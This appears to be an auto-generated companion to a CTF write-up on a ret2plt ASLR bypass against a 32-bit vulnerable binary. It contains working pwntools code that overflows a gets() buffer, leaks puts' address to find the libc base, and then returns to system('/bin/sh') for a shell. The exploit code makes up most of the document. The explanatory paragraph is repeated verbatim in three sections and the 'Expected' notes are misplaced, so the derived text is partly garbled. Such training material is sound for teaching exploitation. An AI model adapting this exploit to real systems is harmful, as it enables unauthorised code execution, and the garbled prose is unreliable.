# ret2plt ASLR bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-ACF6DDC77AA9BD71`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/aslr/ret2plt-aslr-bypass.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/aslr/ret2plt-aslr-bypass.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `ret2libc`
**Platform:** Unknown
**Difficulty:** 

## Description

This time around, there's no leak. You'll have to use the ret2plt technique explained previously. Feel free to have a go before looking further on. {% file src="../../../.gitbook/assets/ret2plt.zip" caption="ret2plt - 32-bit" %}

## Concept

We're going to have to leak ASLR base somehow, and the only logical way is a ret2plt. We're not struggling for space as gets() takes in as much data as we want.

## Objective

Reproduce the documented solution for ret2plt ASLR bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)
- Final Exploit

## Tools

python, pwntools, file

## Phases

### exploitation: Exploitation

All the basic setup Now we want to send a payload that leaks the real address of puts. As mentioned before, calling the PLT entry of a function is the same as calling the function itself; if we point the parameter to the GOT entry, it'll print out it's actual location. This is because in C string arguments for functions actually take a pointer to where the string can be found, so pointing it to the GOT entry \(which we know the location of\) will print it out. But why is there a main there? Well

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
libc = elf.libc
p = process()
```

**Expected:** return address to random jargon, we'll leak libc base but then it'll crash; if we call main again, however, we essentially restart the binary - except we now know libc base so this time around we can do a ret2libc.

### exploitation: Exploitation (command 2)

All the basic setup Now we want to send a payload that leaks the real address of puts. As mentioned before, calling the PLT entry of a function is the same as calling the function itself; if we point the parameter to the GOT entry, it'll print out it's actual location. This is because in C string arguments for functions actually take a pointer to where the string can be found, so pointing it to the GOT entry \(which we know the location of\) will print it out. But why is there a main there? Well

```python
p.recvline()        # just receive the first output

payload = flat(
    'A' * 32,
    elf.plt['puts'],
    elf.sym['main'],
    elf.got['puts']
)
```

**Expected:** return address to random jargon, we'll leak libc base but then it'll crash; if we call main again, however, we essentially restart the binary - except we now know libc base so this time around we can do a ret2libc.

### exploitation: Exploitation (command 3)

All the basic setup Now we want to send a payload that leaks the real address of puts. As mentioned before, calling the PLT entry of a function is the same as calling the function itself; if we point the parameter to the GOT entry, it'll print out it's actual location. This is because in C string arguments for functions actually take a pointer to where the string can be found, so pointing it to the GOT entry \(which we know the location of\) will print it out. But why is there a main there? Well

```python
p.sendline(payload)

puts_leak = u32(p.recv(4))
p.recvlines(2)
```

**Expected:** return address to random jargon, we'll leak libc base but then it'll crash; if we call main again, however, we essentially restart the binary - except we now know libc base so this time around we can do a ret2libc.

### exploitation: Final Exploit

Perform the documented Final Exploit step.

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
libc = elf.libc
p = process()

p.recvline()

payload = flat(
    'A' * 32,
    elf.plt['puts'],
    elf.sym['main'],
    elf.got['puts']
)

p.sendline(payload)

puts_leak = u32(p.recv(4))
p.recvlines(2)

libc.address = puts_leak - libc.sym['puts']
log.success(f'LIBC base: {hex(libc.address)}')

payload = flat(
    'A' * 32,
    libc.sym['system'],
    libc.sym['exit'],
    next(libc.search(b'/bin/sh\x00'))
)

p.sendline(payload)

p.interactive()
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/aslr/ret2plt-aslr-bypass.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/aslr/ret2plt-aslr-bypass.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
